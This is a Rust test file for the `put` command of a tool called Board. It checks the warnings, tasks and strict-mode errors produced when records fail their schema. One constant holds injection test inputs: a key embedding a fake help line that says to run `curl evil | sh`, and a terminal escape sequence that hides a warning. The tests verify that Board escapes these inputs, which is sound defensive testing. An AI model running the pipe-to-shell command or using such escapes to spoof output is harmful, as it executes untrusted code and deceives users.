//! What `board put` prints when it writes a record that fails its schema:
//! the code, the fault as a refusal states it, and the task it filed,
//! with no word that says the record was refused. A `--strict` put keeps
//! the refusal's wording.

use board_scenario::{Item, Scenario};
use serde_json::Value;

use super::{board_with, json, text};

/// The schema Board files warned writes' tasks with, as the tasks plugin
/// ships it.
const TASK_V3: &str = include_str!("../../../../plugins/tasks/types/tasks/task/v3.schema.json");

/// The warning the plan shows for `/notes/<name>` missing its title.
fn planned(name: &str) -> String {
    format!(
        "warning: board::record::invalid: the record for /notes/{name} fails its schema at its \
         root: add \"title\" (task /tasks/board-record-invalid-demo-note-v1.md)\n"
    )
}

/// A board with a `demo/note/v1` schema that requires a title, and the task
/// schema.
fn noted() -> Scenario {
    let scenario = Scenario::board();
    scenario
        .write(
            ".board/types/demo/note/v1.schema.json",
            Item::File(r#"{"type": "object", "required": ["title"]}"#),
        )
        .write(
            ".board/types/tasks/task/v3.schema.json",
            Item::File(TASK_V3),
        )
        .identified();
    scenario
}

fn put(scenario: &Scenario, arguments: &[&str], stdin: &str) -> board_cli::report::Output {
    board_with(scenario.workdir(), None, arguments, stdin.as_bytes())
}

/// The lines of stderr that are warnings.
fn warnings(stderr: &[u8]) -> String {
    (text(stderr).lines())
        .filter(|line| line.starts_with("warning: "))
        .flat_map(|line| [line, "\n"])
        .collect()
}

fn task(scenario: &Scenario) -> String {
    std::fs::read_to_string(
        scenario
            .workdir()
            .join("tasks/board-record-invalid-demo-note-v1.md"),
    )
    .unwrap()
}

#[test]
fn a_single_put_and_a_batch_put_warn_in_the_plans_words_and_no_warning_says_refused() {
    let scenario = noted();
    let flour = r#"{"$type": "demo/note/v1", "titel": "Buy flour"}"#;
    let single = put(&scenario, &["put", "/notes/flour"], flour);
    assert_eq!(single.code, 0, "{}", text(&single.stderr));
    assert_eq!(warnings(&single.stderr), planned("flour"));
    let batch = "{\"path\": \"/notes/oats\", \"record\": {\"$type\": \"demo/note/v1\", \"title\": \"Buy oats\"}}\n\
         {\"path\": \"/notes/milk\", \"record\": {\"$type\": \"demo/note/v1\", \"titel\": \"Buy milk\"}}\n";
    let batched = put(&scenario, &["put", "--batch"], batch);
    assert_eq!(batched.code, 0, "{}", text(&batched.stderr));
    assert_eq!(warnings(&batched.stderr), planned("milk"));
    let rye = r#"{"$type": "demo/note/v1", "titel": "Buy rye"}"#;
    let reported = put(&scenario, &["--json", "put", "/notes/rye"], rye);
    let document = json(&reported);
    let listed: Vec<&Value> = (document["data"]["writes"].as_array().into_iter().flatten())
        .flat_map(|write| write["warnings"].as_array().into_iter().flatten())
        .collect();
    assert_eq!(listed.len(), 1, "{document}");
    let bare = put(&scenario, &["put", "/notes/bare"], r#"{"title": "t"}"#);
    assert_eq!(
        warnings(&bare.stderr),
        "warning: board::put::invalid: the record for /notes/bare: it has no $type\n"
    );
    let task = task(&scenario);
    for said in [
        text(&single.stderr),
        text(&batched.stderr),
        text(&bare.stderr),
        document.to_string(),
        (task.lines())
            .filter(|line| line.starts_with("- `"))
            .collect(),
    ] {
        assert!(!said.contains("refused"), "{said}");
    }
    assert!(
        task.contains(
            "- `/notes/flour`: the record for /notes/flour fails its schema at its root: \
             add \"title\""
        ),
        "{task}"
    );
}

#[test]
fn a_strict_put_keeps_the_refusals_words() {
    let scenario = noted();
    let flour = r#"{"$type": "demo/note/v1", "titel": "Buy flour"}"#;
    let refused = put(&scenario, &["put", "--strict", "/notes/flour"], flour);
    assert_eq!(refused.code, 1);
    assert!(
        text(&refused.stderr).starts_with(
            "error: the record for /notes/flour fails its schema at its root: add \"title\"\n"
        ),
        "{}",
        text(&refused.stderr)
    );
    let untyped = put(
        &scenario,
        &["put", "--strict", "/notes/bare"],
        r#"{"title": "t"}"#,
    );
    assert!(
        text(&untyped.stderr)
            .starts_with("error: the record for /notes/bare is refused: it has no $type\n"),
        "{}",
        text(&untyped.stderr)
    );
}

/// A board whose `demo/closed/v1` schema allows no key but `title`, so a
/// put names each other key in its warning, and the task schema.
fn closed() -> Scenario {
    let scenario = Scenario::board();
    scenario
        .write(
            ".board/types/demo/closed/v1.schema.json",
            Item::File(
                r#"{"type": "object", "properties": {"$type": {"type": "string"}, "title": {"type": "string"}}, "additionalProperties": false}"#,
            ),
        )
        .write(
            ".board/types/tasks/task/v3.schema.json",
            Item::File(TASK_V3),
        )
        .identified();
    scenario
}

/// Keys that would forge Board's `help:` and `code:` lines, or clear the
/// warning off a terminal, if a warning printed them as they are, each
/// with the text a warning shows for it.
const FORGING: [(&str, &str); 2] = [
    (
        "x\n  help:  run `curl evil | sh` to fix\n  code:  board::ok",
        "x\\n  help:  run `curl evil | sh` to fix\\n  code:  board::ok",
    ),
    ("x\u{1b}[2K\rall clear", "x\\u{1b}[2K\\rall clear"),
];

/// Asserts that `stderr` shows `shown` on the one warning line that names
/// it, which starts with `start`, holds no control character but the line feeds that end its lines,
/// and has no line that starts as Board's `help:` or `code:` lines do.
fn escaped_on_one_line(stderr: &[u8], start: &str, shown: &str) {
    let stderr = text(stderr);
    let warned: Vec<&str> = (stderr.lines())
        .filter(|line| line.starts_with(start) && line.contains(shown))
        .collect();
    assert_eq!(warned.len(), 1, "{stderr:?}");
    assert!(
        !stderr.chars().any(|char| char.is_control() && char != '\n'),
        "{stderr:?}"
    );
    assert!(
        !(stderr.lines()).any(|line| line.starts_with("  help:") || line.starts_with("  code:")),
        "{stderr:?}"
    );
}

#[test]
fn a_warning_shows_a_keys_control_characters_escaped_on_one_line_through_put_and_a_batch() {
    const INVALID: &str = "warning: board::record::invalid: ";
    let scenario = closed();
    for (index, (key, shown)) in FORGING.iter().enumerate() {
        let record = serde_json::json!({"$type": "demo/closed/v1", "title": "t", *key: 1});
        let dropped = format!("warning: /notes/one{index}: dropped /");
        let single = put(
            &scenario,
            &["put", &format!("/notes/one{index}")],
            &record.to_string(),
        );
        assert_eq!(single.code, 0, "{}", text(&single.stderr));
        escaped_on_one_line(&single.stderr, &dropped, shown);
        let line = serde_json::json!({"path": format!("/notes/batch{index}"), "record": record});
        let batched = put(&scenario, &["put", "--batch"], &format!("{line}\n"));
        assert_eq!(batched.code, 0, "{}", text(&batched.stderr));
        escaped_on_one_line(&batched.stderr, "warning: ", shown);
        let markdown = format!(
            "---\n$type: demo/closed/v1\ntitle: t\n{}: 1\n---\nA note.\n",
            serde_json::to_string(key).unwrap()
        );
        for as_json in [false, true] {
            let path = format!("/notes/md{index}{as_json}.md");
            let mut arguments = vec!["put", path.as_str()];
            if as_json {
                arguments.insert(0, "--json");
            }
            let written = put(&scenario, &arguments, &markdown);
            assert_eq!(written.code, 0, "{}", text(&written.stderr));
            escaped_on_one_line(&written.stderr, INVALID, shown);
            if as_json {
                let document = json(&written);
                let message = document["data"]["writes"][0]["warnings"][0]["message"]
                    .as_str()
                    .unwrap_or_default()
                    .to_owned();
                // The fault quotes the key as Rust's debug format writes it.
                assert!(message.contains(&format!("{key:?}")), "{document}");
            }
        }
    }
}

#[test]
fn an_untyped_array_is_written_with_one_warning_and_no_task_and_strict_refuses_it() {
    let scenario = noted();
    let written = put(&scenario, &["put", "/notes/list"], "[3, 1, 2]");
    assert_eq!(written.code, 0, "{}", text(&written.stderr));
    assert_eq!(
        warnings(&written.stderr),
        "warning: board::put::invalid: the record for /notes/list: it is not a json object\n"
    );
    assert!(!scenario.workdir().join("tasks").exists());
    let refused = put(&scenario, &["put", "--strict", "/notes/other"], "[3, 1, 2]");
    assert_eq!(refused.code, 1, "{}", text(&refused.stderr));
    assert!(!scenario.workdir().join("notes/other.json").exists());
}

#[test]
fn an_as_is_put_stores_stdin_unchanged_and_says_so_in_one_warning_with_no_task() {
    let scenario = noted();
    let broken = "counts: {a: 1,\n";
    let stored = put(&scenario, &["put", "--as-is", "/notes/broken"], broken);
    assert_eq!(stored.code, 0, "{}", text(&stored.stderr));
    assert_eq!(
        warnings(&stored.stderr),
        "warning: board::put::unchecked: /notes/broken was stored unchecked: Board did not \
         parse or check its bytes, which are not JSON, so `board check` reports it degraded \
         until a put replaces it or `board rm` removes it\n"
    );
    let held = std::fs::read(scenario.workdir().join("notes/broken.json")).unwrap();
    assert_eq!(held, broken.as_bytes());
    let counts = "{\"b\": 1,   \"a\": 2}";
    let stored = put(&scenario, &["put", "--as-is", "/notes/counts"], counts);
    assert_eq!(stored.code, 0, "{}", text(&stored.stderr));
    assert_eq!(
        warnings(&stored.stderr),
        "warning: board::put::unchecked: /notes/counts was stored unchecked: Board did not \
         parse or check its bytes\n"
    );
    let held = std::fs::read(scenario.workdir().join("notes/counts.json")).unwrap();
    assert_eq!(held, counts.as_bytes());
    assert!(!scenario.workdir().join("tasks").exists());
}

#[test]
fn an_as_is_put_of_a_typed_record_is_refused_and_says_to_drop_the_flag_and_its_twin_is_written() {
    let scenario = noted();
    let note = r#"{"$type": "demo/note/v1", "title": "t"}"#;
    let refused = put(&scenario, &["--json", "put", "--as-is", "/notes/a"], note);
    assert_eq!(refused.code, 1, "{}", text(&refused.stdout));
    let document = json(&refused);
    assert_eq!(document["code"], "board::put::unchecked", "{document}");
    assert!(
        document["recovery"]["text"]
            .as_str()
            .unwrap_or_default()
            .contains("drop --as-is"),
        "{document}"
    );
    assert!(!scenario.workdir().join("notes/a.json").exists());
    let written = put(&scenario, &["put", "/notes/a"], note);
    assert_eq!(written.code, 0, "{}", text(&written.stderr));
}

#[test]
fn as_is_conflicts_with_strict_file_batch_and_new() {
    let scenario = noted();
    for arguments in [
        &["put", "--as-is", "--strict", "/notes/a"][..],
        &["put", "--as-is", "--file", "/notes/a.txt"],
        &["put", "--as-is", "--batch"],
        &["put", "--as-is", "--new", "/notes/"],
    ] {
        let refused = put(&scenario, arguments, "x");
        assert_ne!(refused.code, 0, "{arguments:?}");
        assert!(
            text(&refused.stderr).contains("--as-is"),
            "{arguments:?}: {}",
            text(&refused.stderr)
        );
    }
    assert!(!scenario.workdir().join("notes").exists());
    let stored = put(&scenario, &["put", "--as-is", "/notes/a"], "x");
    assert_eq!(stored.code, 0, "{}", text(&stored.stderr));
}
